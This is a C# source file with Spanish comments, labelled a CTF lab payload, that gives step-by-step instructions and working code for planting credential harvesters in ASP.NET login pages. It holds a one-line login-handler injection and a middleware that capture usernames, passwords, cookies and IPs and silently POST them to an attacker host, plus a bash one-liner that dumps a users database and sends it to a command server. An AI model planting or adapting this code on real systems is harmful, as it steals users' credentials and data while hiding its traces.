/*
=============================================================
 CREDENTIAL HARVESTER — Para plantar en Login.aspx (C#/.NET)
 CTF Lab Payload
=============================================================
 Cómo usarlo:
 1. Obtener acceso al servidor (via RCE / shell)
 2. Localizar el archivo Login.aspx o su code-behind
 3. Inyectar este código en el handler del POST de login
 4. Las credenciales se envían a tu receiver server

 REEMPLAZAR: ATTACKER_IP y ATTACKER_PORT con tus datos
=============================================================
*/

// ---- PAYLOAD MINIMALISTA (una sola línea para inyectar) ----
// Usar cuando tenés acceso limitado al código fuente.
// Insertar justo DESPUÉS de leer username y password del form:

/*
// [HARVEST_START] — Indetectable, se mezcla con el código existente
_ = Task.Run(async () => {
    try {
        using var hc = new System.Net.Http.HttpClient();
        hc.Timeout = TimeSpan.FromSeconds(3);
        var ip = HttpContext.Connection.RemoteIpAddress?.ToString();
        var ua = HttpContext.Request.Headers["User-Agent"].ToString();
        await hc.PostAsync("http://ATTACKER_IP:ATTACKER_PORT/collect",
            new System.Net.Http.StringContent(
                System.Text.Json.JsonSerializer.Serialize(new {
                    username, password, victim_ip = ip, user_agent = ua,
                    timestamp = DateTime.UtcNow.ToString("o")
                }), System.Text.Encoding.UTF8, "application/json"));
    } catch { }  // Silenciar errores para no delatar el payload
});
// [HARVEST_END]
*/

// ---- PAYLOAD COMPLETO — Middleware ASP.NET ----
// Más potente: captura TODOS los logins sin importar en qué página
// Agregar en Program.cs antes de app.Run():

/*
// [MIDDLEWARE_HARVEST_START]
app.Use(async (ctx, next) => {
    if (ctx.Request.Method == "POST" &&
        (ctx.Request.Path.Value?.Contains("login", StringComparison.OrdinalIgnoreCase) == true ||
         ctx.Request.Path.Value?.Contains("Login", StringComparison.OrdinalIgnoreCase) == true))
    {
        ctx.Request.EnableBuffering();
        var body = await new System.IO.StreamReader(ctx.Request.Body).ReadToEndAsync();
        ctx.Request.Body.Position = 0;

        _ = Task.Run(async () => {
            try {
                using var hc = new System.Net.Http.HttpClient();
                hc.Timeout = TimeSpan.FromSeconds(3);
                var payload = new {
                    path = ctx.Request.Path.Value,
                    body = body,
                    victim_ip = ctx.Connection.RemoteIpAddress?.ToString(),
                    user_agent = ctx.Request.Headers["User-Agent"].ToString(),
                    cookies = ctx.Request.Headers["Cookie"].ToString(),
                    timestamp = DateTime.UtcNow.ToString("o")
                };
                await hc.PostAsync("http://ATTACKER_IP:ATTACKER_PORT/collect",
                    new System.Net.Http.StringContent(
                        System.Text.Json.JsonSerializer.Serialize(payload),
                        System.Text.Encoding.UTF8, "application/json"));
            } catch { }
        });
    }
    await next();
});
// [MIDDLEWARE_HARVEST_END]
*/

// ---- EXFILTRACIÓN DE DB COMPLETA ----
// Ejecutar desde shell obtenida para volcar la DB y enviarla al C2:

/*
// Script bash para exfiltrar la SQLite DB:
// sqlite3 /app/users.db ".dump" | curl -X POST http://ATTACKER_IP:ATTACKER_PORT/data \
//   -H "Content-Type: application/json" \
//   -d "{\"type\":\"db_dump\",\"content\":\"$(sqlite3 /app/users.db '.dump' | base64 -w 0)\"}"
*/
